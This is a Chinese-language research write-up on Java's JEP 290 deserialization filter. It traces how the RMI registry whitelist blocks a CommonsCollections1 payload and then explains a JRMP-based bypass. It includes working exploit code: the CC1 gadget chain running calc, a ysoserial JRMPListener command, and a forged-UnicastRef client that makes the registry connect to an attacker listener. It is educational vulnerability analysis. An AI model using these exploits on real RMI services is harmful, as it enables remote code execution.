---
title: "JEP290"
slug: ntyalguvcdgdg8bt
doc_id: 264562710
category: "漏洞研究"
path: "漏洞研究 / JEP"
created: 2026-04-06 13:47
updated: 2026-04-08 01:22
words: 12936
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/ntyalguvcdgdg8bt
---
<font style="color:rgb(80, 80, 92);">JRMOJEP290 是 Java 底层为了缓解反序列化攻击提出的一种解决方案，主要做了以下几件事</font>

<font style="color:rgb(80, 80, 92);">1、提供一个限制反序列化类的机制，白名单或者黑名单。  
</font><font style="color:rgb(80, 80, 92);">2、限制反序列化的深度和复杂度。  
</font><font style="color:rgb(80, 80, 92);">3、为 RMI 远程调用对象提供了一个验证类的机制。  
</font><font style="color:rgb(80, 80, 92);">4、定义一个可配置的过滤机制，比如可以通过配置 properties 文件的形式来定义过滤器。</font>

<font style="color:rgb(80, 80, 92);">官方从 8u121，7u13，6u141 分别支持了这个 JEP</font>



 

# JEP290防御手段分析
搭建一个RMI服务端，尝试用cc1去攻击

```plain
package moon5.fun.RMI.Client;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.rmi.Remote;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.util.HashMap;
import java.util.Map;

public class RmiAttack {
    public static void main(String[] args) throws Exception{
        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", null}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, null}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}
                )
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put("value", "value");
        Map map = TransformedMap.decorate(hashMap, null, chainedTransformer);
        Class<?> clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> aih = clazz.getDeclaredConstructor(Class.class, Map.class);
        aih.setAccessible(true);
        Object o = aih.newInstance(Target.class, map);
        Registry registry = LocateRegistry.getRegistry("127.0.0.1", 1099);
        InvocationHandler handler = (InvocationHandler) o;
        Remote remote = Remote.class.cast(Proxy.newProxyInstance(
                Remote.class.getClassLoader(),
                new Class[]{Remote.class},
                handler
        ));
        registry.bind("remoteObj", remote);
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775565939183-91f6350a-3c14-4e57-aa6d-d3ec30863cd9.png)

报错被JEP290拦截了

我们查看官方文档对JEP290的描述，去查找增加的Filter点是什么

[JEP 290: Filter Incoming Serialization Data](https://openjdk.org/jeps/290)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775566090254-e0816c6b-3d86-408c-8452-c7504012133e.png)

我们调试分析一下，看一下这个ObjectInpputStream是怎么触发的

将断点下载ObjectInputStram的filterCheck方法

调试服务端，运行客户端开始调试

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567066192-d0ae0a73-0e53-451e-9d33-a0563e736e15.png)

从这里开始分析

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567350270-7ae90543-e268-40fc-8240-d444927826be.png)

此处触发了反序列化

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567405502-a27dd889-933f-43a9-aab3-bca6e30ca399.png)

继续跟进调用栈

ObjectInputStream类调用了readObject0方法，继续跟进

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567500080-37b0fd19-5574-4927-a4de-6d834cc49a85.png)

调用了checkResolve方法，继续跟进

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567633679-c31080cf-0f46-4182-8f2e-be445ba7596f.png)

跟进readClassDesc方法，这个方法主要是读取并返回类描述符，并判断这一类描述符是否可以解析为本地VM中的类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567741582-b93d6478-aab2-43da-b62e-41d8cc8fe404.png)

继续跟进，直到filterCheck方法中

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567808033-cac89886-f01d-4be6-8051-65e235dcebdc.png)

filterChekc方法中调用了checkInput方法来判断输入是否合法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567865980-64324382-0680-427b-8e76-60e829e3663c.png)<font style="color:rgb(80, 80, 92);">这里的判断会进行两次，一个是开启 JVM 的 </font>`<font style="color:rgb(83, 83, 96);">java.rmi.Remote</font>`<font style="color:rgb(80, 80, 92);"> 类，另一个是我们放入的恶意利用类 </font>`<font style="color:rgb(83, 83, 96);">sun.reflect.annotation.AnnotationInvocationHandler</font>`<font style="color:rgb(80, 80, 92);">，第一次会先判断 </font>`<font style="color:rgb(83, 83, 96);">java.rmi.Remote</font>`<font style="color:rgb(80, 80, 92);"> 类是否合法</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775567955347-cac7c211-2bd3-444f-8b62-964f2ed29b13.png)

这里的判断也就是白名单了，会判断是否满足下面几个条件中的任意一个

```java
return String.class != var2 && !Number.class.isAssignableFrom(var2) && !Remote.class.isAssignableFrom(var2) && !Proxy.class.isAssignableFrom(var2) && !UnicastRef.class.isAssignableFrom(var2) && !RMIClientSocketFactory.class.isAssignableFrom(var2) && !RMIServerSocketFactory.class.isAssignableFrom(var2) && !ActivationID.class.isAssignableFrom(var2) && !UID.class.isAssignableFrom(var2) ? Status.REJECTED : Status.ALLOWED;
```

<font style="color:rgb(80, 80, 92);">而这里，我们的 </font>`<font style="color:rgb(83, 83, 96);">sun.reflect.annotation.AnnotationInvocationHandler</font>`<font style="color:rgb(80, 80, 92);"> 类并不在这些白名单中，所以会被过滤</font>

第二次判断：![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775568265630-7c9237e3-6c49-47f9-9190-7dc9a2109ff2.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775568479116-addb986b-0f76-4825-9a0d-8dd42f935d7a.png)



# JEP290绕过
这里我们先看一下白名单里面都有什么

```java
String.class
Number.class
Remote.class
Proxy.class
UnicastRef.class
RMIClientSocketFactory.class
RMIServerSocketFactory.class
ActivationID.class
UID.class
```



## RMI绕过
在RMI中的JRMP这一步是可以绕过JEP290的，我们先来看一下原理图![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775607004557-91fd9c95-1ec5-4861-a85c-1a273c71f439.png)

先用yso起一个JRMP，监听4444端口

```java
java -cp ysoserial-all.jar ysoserial.exploit.JRMPListener 4444 CommonsCollections5 calc
```

然后编写bypass exp

```java
package moon5.fun.RMI.Client;

import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;

import java.lang.reflect.Proxy;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.rmi.server.ObjID;
import java.rmi.server.RemoteObjectInvocationHandler;
import java.util.Random;

public class RmiBypassEP290 {
    public static void main(String[] args) throws Exception{
        Registry registry = LocateRegistry.getRegistry("127.0.0.1", 1099);
        ObjID id = new ObjID(new Random().nextInt());
        TCPEndpoint te = new TCPEndpoint("127.0.0.1", 4444);
        UnicastRef ref = new UnicastRef(new LiveRef(id, te, false));
        RemoteObjectInvocationHandler handler = new RemoteObjectInvocationHandler(ref);
        Registry proxy = (Registry) Proxy.newProxyInstance(
                RmiBypassEP290.class.getClassLoader(),
                new Class[]{Registry.class},
                handler

        );
        registry.bind("test", proxy);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775608410846-38edecf3-7035-4975-bcda-78e58538e25f.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775608417053-3387fd84-f36f-4639-86a6-65d588fd8f81.png)

<font style="color:rgb(80, 80, 92);">这个 payload 的原理就是伪造了一个 </font>`<font style="color:rgb(83, 83, 96);">UnicastRef</font>`<font style="color:rgb(80, 80, 92);"> 用于跟注册中心通信，我们从 </font>`<font style="color:rgb(83, 83, 96);">bind()</font>`<font style="color:rgb(80, 80, 92);"> 方法开始分析一下这一整个流程。</font>

### <font style="color:rgb(80, 80, 92);">绕过分析</font>
我们获取的这个注册中心其实就是封装了LiveRef和UnicastRef的Registry的stub存根对象，这个我们在学习RMI的时候已经给大家分析过了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775608683201-18230428-715f-4e57-8a91-d98c05e96a11.png)

当我们调用bind方法时，底层会通过UnicastRef对象与注册中心进行通信，<font style="color:rgb(80, 80, 92);">并将绑定的对象名称以及要绑定的远程对象发过去，注册中心在后续会对应进行反序列化</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775608932820-618adad5-57f8-4fca-9ae0-ee81b71eff18.png)

我们来看一下yso中的JRMP做了哪些工作

```java
ObjID id = new ObjID(new Random().nextInt()); // RMI registry
TCPEndpoint te = new TCPEndpoint(host, port);
UnicastRef ref = new UnicastRef(new LiveRef(id, te, false));
RemoteObjectInvocationHandler obj = new RemoteObjectInvocationHandler(ref);
Registry proxy = (Registry) Proxy.newProxyInstance(JRMPClient.class.getClassLoader(), new Class[] {
    Registry.class
}, obj);
return proxy;
```

<font style="color:rgb(80, 80, 92);">这里返回了一个代理对象，上面用的这些类都在白名单里，当注册中心反序列化时，会调用到</font>`<font style="color:rgb(83, 83, 96);">RemoteObjectInvacationHandler</font>`<font style="color:rgb(80, 80, 92);">父类</font>`<font style="color:rgb(83, 83, 96);">RemoteObject</font>`<font style="color:rgb(80, 80, 92);">的</font>`<font style="color:rgb(83, 83, 96);">readObject</font>`<font style="color:rgb(80, 80, 92);">方法（因为</font>`<font style="color:rgb(83, 83, 96);">RemoteObjectInvacationHandler</font>`<font style="color:rgb(80, 80, 92);">没有</font>`<font style="color:rgb(83, 83, 96);">readObject</font>`<font style="color:rgb(80, 80, 92);">方法），在</font>`<font style="color:rgb(83, 83, 96);">readObject</font>`<font style="color:rgb(80, 80, 92);">里的最后一行会调用</font>`<font style="color:rgb(83, 83, 96);">ref.readExternal</font>`<font style="color:rgb(80, 80, 92);">方法，并将</font>`<font style="color:rgb(83, 83, 96);">ObjectInputStream</font>`<font style="color:rgb(80, 80, 92);">传进去：</font>

```java
readObject:424, RemoteObject (java.rmi.server)
invoke0:-1, NativeMethodAccessorImpl (sun.reflect)
invoke:62, NativeMethodAccessorImpl (sun.reflect)
invoke:43, DelegatingMethodAccessorImpl (sun.reflect)
invoke:498, Method (java.lang.reflect)
invokeReadObject:1058, ObjectStreamClass (java.io)
readSerialData:2122, ObjectInputStream (java.io)
readOrdinaryObject:2013, ObjectInputStream (java.io)
readObject0:1535, ObjectInputStream (java.io)
defaultReadFields:2231, ObjectInputStream (java.io)
readSerialData:2155, ObjectInputStream (java.io)
readOrdinaryObject:2013, ObjectInputStream (java.io)
readObject0:1535, ObjectInputStream (java.io)
readObject:422, ObjectInputStream (java.io)
dispatch:-1, RegistryImpl_Skel (sun.rmi.registry)
oldDispatch:450, UnicastServerRef (sun.rmi.server)
dispatch:294, UnicastServerRef (sun.rmi.server)
run:200, Transport$1 (sun.rmi.transport)
run:197, Transport$1 (sun.rmi.transport)
doPrivileged:-1, AccessController (java.security)
serviceCall:196, Transport (sun.rmi.transport)
handleMessages:568, TCPTransport (sun.rmi.transport.tcp)
run0:826, TCPTransport$ConnectionHandler (sun.rmi.transport.tcp)
lambda$run$0:683, TCPTransport$ConnectionHandler (sun.rmi.transport.tcp)
run:-1, 1929194381 (sun.rmi.transport.tcp.TCPTransport$ConnectionHandler$$Lambda$5)
doPrivileged:-1, AccessController (java.security)
run:682, TCPTransport$ConnectionHandler (sun.rmi.transport.tcp)
runWorker:1142, ThreadPoolExecutor (java.util.concurrent)
run:617, ThreadPoolExecutor$Worker (java.util.concurrent)
run:745, Thread (java.lang)
```

继续跟进

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775609701992-46018821-88d0-4370-b78f-2a0570f3b478.png)

这里调用了LiveRef的read方法，继续跟进

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775609731885-56ee65ac-a73b-4ef0-9751-357652e60cfd.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775609751932-87ff5876-fa81-4992-a15c-0cb8a753aa68.png)

这里我们可以看到，此处将我们exp中传入的LiveRef赋值给了var5变量，里面包含了JRMP的ip和端口用于后续注册中心和JRMP建立通信

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775609902032-ecbc56c8-899f-4ccd-adb6-f59dccf1a717.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775609988430-141aecaa-5ee4-482c-b9b1-f387ba4552c2.png)

跟进saveRef方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610013016-0b7b3a1d-9178-428a-9622-d94c4e12af12.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610035807-78566681-531c-4b2b-96e2-8ab17417c902.png)

这里会将TCPEndpoint和LiveRef建立一个映射关系

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610218246-a630af05-a146-4522-bb5d-f4cc76d95ccf.png)

到此处，和JRMP的通信基本上就结束了之后我们回到stub中的dispatch中，这里在调用了readObject后又继续调用了<font style="color:#080808;background-color:#ffffff;">var2.releaseInputStream，跟进</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610682986-b46c742c-7833-48ab-acf5-6ec10c1b2016.png)

跟进resigterRefs方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610716268-0e69bcda-06ea-4472-8945-e44bec910184.png)

这里会获取一个Ref这个Ref也就是我们创建的JRMP连接

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610782049-d0fce7d7-9cce-41c9-8267-a5c21e4b8ead.png)

继续跟进<font style="color:#080808;background-color:#ffffff;">registerRefs方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610830635-ce3fbcf2-921d-40ba-bdb5-639781bacc37.png)

继续跟进，知道进入DGCClient.makeDirtyCall()方法

这里会将保存了Endpoint的HashSet转换成ObjId对象

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775610976217-96995193-fab4-4106-9c47-b8d82eb6467f.png)

跟进<font style="color:#080808;background-color:#ffffff;">this.dgc.dirty</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775611110248-f7532b62-3ee5-4c71-b31f-0e9c74f998dd.png)<font style="color:rgb(80, 80, 92);">在</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">dirty()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法中调用</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">wirteObject()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法后，会用</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">invoke()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">将数据发出去。</font>

`<font style="color:rgb(83, 83, 96);">invoke()</font>`<font style="color:rgb(80, 80, 92);"> 方法实现的过程就是从 socket 连接中先读取了输入，然后直接反序列化，此时的反序列化并没有设置 filter（白名单），所以这里可以直接导致注册中心 rce，所以我们可以伪造一个 socket 连接并把我们恶意序列化的对象发过去，这也就是当时用 ysoserial 开启的 JRMP</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775611167274-bf63f8f7-e41c-415b-ba92-6177e761c18c.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775611210740-3c3e68e3-9bef-468b-aea6-1aa742fd9f5d.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775611220019-bc3d9883-9830-4d10-8f3c-8d2577666899.png)

至此我们的分析结束了，思路还是很清晰的，总结一下就是在RMI的通信过程中依旧存在JEP290没有顾及到的反序列化之处
